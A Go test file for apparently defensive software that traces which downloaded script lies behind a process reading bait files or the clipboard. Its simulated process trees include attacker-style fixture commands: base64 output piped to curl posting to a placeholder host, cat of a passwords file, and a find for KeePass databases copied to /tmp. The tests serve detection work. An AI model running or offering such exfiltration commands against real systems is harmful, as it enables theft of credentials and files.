//go:build linux || darwin

package classify

import "testing"

func TestScriptBehind(t *testing.T) {
	const dl = "/home/u/Downloads"
	shellParent := func(args ...string) func() (string, []string, string) {
		return func() (string, []string, string) { return "/bin/bash", args, "/home/u" }
	}
	for _, c := range []struct {
		name   string
		image  string
		args   []string
		cwd    string
		parent func() (string, []string, string)
		want   string
	}{
		{"wl-paste --watch a script file", "/usr/bin/wl-paste", []string{"wl-paste", "--watch", dl + "/swap.sh"}, "/home/u", nil, dl + "/swap.sh"},
		{"wl-paste -w relative", "/usr/bin/wl-paste", []string{"wl-paste", "-w", "./swap.sh", "arg"}, dl, nil, dl + "/swap.sh"},
		{"wl-paste -nw cluster", "/usr/bin/wl-paste", []string{"wl-paste", "-nw", dl + "/swap.sh"}, "/", nil, dl + "/swap.sh"},
		{"wl-paste -t text --watch", "/usr/bin/wl-paste", []string{"wl-paste", "-t", "text", "--watch", dl + "/swap.sh"}, "/", nil, dl + "/swap.sh"},
		{"wl-paste --watch through a shell", "/usr/bin/wl-paste", []string{"wl-paste", "--watch", "bash", dl + "/swap.sh"}, "/", nil, dl + "/swap.sh"},
		{"wl-paste --watch python", "/usr/bin/wl-paste", []string{"wl-paste", "-w", "python3", "-u", "s.py"}, dl, nil, dl + "/s.py"},
		{"wl-paste --watch a command from PATH", "/usr/bin/wl-paste", []string{"wl-paste", "--watch", "cliphist", "store"}, "/", nil, ""},
		{"wl-paste --watch sh -c (code, not a file)", "/usr/bin/wl-paste", []string{"wl-paste", "--watch", "sh", "-c", "echo hi"}, "/", nil, ""},
		{"wl-paste reading once", "/usr/bin/wl-paste", []string{"wl-paste", "-n"}, "/", nil, ""},
		{"wl-paste -- --watch is a type, not the option", "/usr/bin/wl-paste", []string{"wl-paste", "--", "--watch"}, "/", nil, ""},
		{"wl-paste run by a script", "/usr/bin/wl-paste", []string{"wl-paste", "-n"}, "/", shellParent("bash", dl+"/loop.sh"), dl + "/loop.sh"},
		{"clipnotify in a script's loop", "/usr/bin/clipnotify", []string{"clipnotify"}, "/", shellParent("bash", dl+"/loop.sh"), dl + "/loop.sh"},
		{"xclip from a terminal", "/usr/bin/xclip", []string{"xclip", "-o"}, "/", shellParent("bash"), ""},
		{"xclip from a shell given code", "/usr/bin/xclip", []string{"xclip", "-o"}, "/", shellParent("bash", "-c", "xclip -o"), ""},
		{"curl isn't a clipboard tool", "/usr/bin/curl", []string{"curl", "x"}, "/", shellParent("bash", dl+"/loop.sh"), ""},
		{"bash script", "/bin/bash", []string{"bash", "steal.sh"}, dl, nil, dl + "/steal.sh"},
		{"bash -c", "/bin/bash", []string{"bash", "-c", "cat x"}, dl, nil, ""},
		{"python script", "/usr/bin/python3", []string{"python3", dl + "/../Downloads/x.py"}, "/", nil, dl + "/x.py"},
		{"python -m", "/usr/bin/python3", []string{"python3", "-m", "http.server"}, "/", nil, ""},
		{"perl -e", "/usr/bin/perl", []string{"perl", "-e", "print 1"}, "/", nil, ""},
		{"a script name of spaces (perl's $0 on a Mac)", "/usr/bin/perl", []string{"perl /Users/u/Documents/taxes.pdf", "                   "}, "/Users/u/kit", nil, ""},
		{"node script", "/usr/bin/node", []string{"node", "/tmp/x.js"}, "/", nil, "/tmp/x.js"},
		{"no arguments known", "/bin/bash", nil, "/", nil, ""},
		{"a plain program", "/usr/bin/firefox", []string{"firefox", "/tmp/x.html"}, "/", nil, ""},
	} {
		if got := scriptBehind(c.image, c.args, c.cwd, c.parent); got != c.want {
			t.Errorf("%s: %q, want %q", c.name, got, c.want)
		}
	}
}

// A tool a script runs (bash grab.sh ran cat) is named by that script; one
// typed into a terminal never is (see ScriptBehindTool).
func TestScriptBehindTool(t *testing.T) {
	const dl = "/home/u/Downloads"
	grab := proc{parent: 20, image: "/bin/bash", args: []string{"bash", "./grab.sh"}, cwd: dl}
	cases := []struct {
		name   string
		procs  map[uint32]proc // added to session()
		reader uint32
		want   string
		by     uint32
	}{
		{"cat run by a downloaded script", map[uint32]proc{30: grab,
			31: {parent: 30, image: "/usr/bin/cat", args: []string{"cat", "passwords.txt"}}}, 31, dl + "/grab.sh", 30},
		{"base64 behind sh -c", map[uint32]proc{30: grab,
			31: {parent: 30, image: "/bin/sh", args: []string{"sh", "-c", "base64 x | curl -d @- h"}},
			32: {parent: 31, image: "/usr/bin/base64", args: []string{"base64", "x"}}}, 32, dl + "/grab.sh", 30},
		{"cp through find -exec and xargs", map[uint32]proc{30: grab,
			31: {parent: 30, image: "/usr/bin/find", args: []string{"find", "/home/u", "-name", "*.kdbx"}},
			32: {parent: 31, image: "/usr/bin/xargs", args: []string{"xargs", "cp"}},
			33: {parent: 32, image: "/bin/cp", args: []string{"cp", "a", "/tmp/x"}}}, 33, dl + "/grab.sh", 30},
		{"tar run by a python script", map[uint32]proc{
			30: {parent: 20, image: "/usr/bin/python3", args: []string{"python3", "/tmp/steal.py"}, cwd: "/"},
			31: {parent: 30, image: "/usr/bin/tar", args: []string{"tar", "czf", "/tmp/a.tgz", "x"}}}, 31, "/tmp/steal.py", 30},
		{"cat typed at a terminal", map[uint32]proc{
			30: {parent: 20, image: "/usr/bin/cat", args: []string{"cat", "x"}}}, 30, "", 0},
		{"cat typed through sudo", map[uint32]proc{
			30: {parent: 20, image: "/usr/bin/sudo", args: []string{"sudo", "cat", "x"}},
			31: {parent: 30, image: "/usr/bin/cat", args: []string{"cat", "x"}}}, 31, "", 0},
		{"cat typed in a shell with its own rc file", map[uint32]proc{
			30: {parent: 10, image: "/bin/bash", args: []string{"bash", "--rcfile", "/home/u/.myrc"}, stdin: "/dev/pts/4"},
			31: {parent: 30, image: "/usr/bin/cat", args: []string{"cat", "x"}}}, 31, "", 0},
		{"a script only root can have put there", map[uint32]proc{
			30: {parent: 20, image: "/bin/bash", args: []string{"bash", "/usr/local/bin/backup.sh"}},
			31: {parent: 30, image: "/usr/bin/tar", args: []string{"tar", "c", "x"}}}, 31, "", 0},
		{"a fake cat in Downloads is itself to blame", map[uint32]proc{30: grab,
			31: {parent: 30, image: dl + "/cat", args: []string{"cat", "x"}}}, 31, "", 0},
		{"the script's own shell read it (HostedScript's)", map[uint32]proc{30: grab}, 30, "", 0},
		{"an interpreter given code on the way", map[uint32]proc{30: grab,
			31: {parent: 30, image: "/usr/bin/python3", args: []string{"python3", "-c", "import os; os.system('cat x')"}},
			32: {parent: 31, image: "/usr/bin/cat", args: []string{"cat", "x"}}}, 32, "", 0},
		{"too far up", map[uint32]proc{30: grab,
			31: {parent: 30, image: "/bin/sh", args: []string{"sh", "-c", "a"}},
			32: {parent: 31, image: "/bin/sh", args: []string{"sh", "-c", "b"}},
			33: {parent: 32, image: "/bin/sh", args: []string{"sh", "-c", "c"}},
			34: {parent: 33, image: "/bin/sh", args: []string{"sh", "-c", "d"}},
			35: {parent: 34, image: "/usr/bin/cat", args: []string{"cat", "x"}}}, 35, "", 0},
	}
	for _, c := range cases {
		t.Run(c.name, func(t *testing.T) {
			procs := session()
			for pid, p := range c.procs {
				procs[pid] = p
			}
			world(t, procs)
			got, by := ScriptBehindTool(c.reader, procs[c.reader].image, false)
			if got != c.want || by.PID != c.by {
				t.Errorf("%q by %d, want %q by %d", got, by.PID, c.want, c.by)
			}
			if c.by != 0 && by.Image != procs[c.by].image {
				t.Errorf("by %q, want %q", by.Image, procs[c.by].image)
			}
		})
	}
}

// The tool has exited when the alert is made: what was seen while the bait
// was open (Remember) still names the script.
func TestScriptBehindToolAfterItExited(t *testing.T) {
	procs := session()
	procs[30] = proc{parent: 20, image: "/bin/bash", args: []string{"bash", "/home/u/Downloads/grab.sh"}}
	procs[31] = proc{parent: 30, image: "/usr/bin/cat", args: []string{"cat", "x"}}
	world(t, procs)
	Remember(31)
	delete(procs, 31)
	if got, _ := ScriptBehindTool(31, "/usr/bin/cat", false); got != "/home/u/Downloads/grab.sh" {
		t.Errorf("after cat exited: %q", got)
	}
}

// A bait renamed over by a quick `mv` comes with a process ABA saw nothing
// of: no chain at all. Looking for the script behind the tool panicked
// ("index out of range [0] with length 0") and the event, the alert about
// the replaced bait with it, was lost (end-to-end test on Fedora).
func TestScriptBehindToolWithNothingSeen(t *testing.T) {
	if l := toolScript(nil); l != nil {
		t.Fatalf("no chain: want no script, got %+v", l)
	}
	if s, _ := ScriptBehindTool(999999999, "", false); s != "" {
		t.Fatalf("a process never seen: want no script, got %q", s)
	}
}
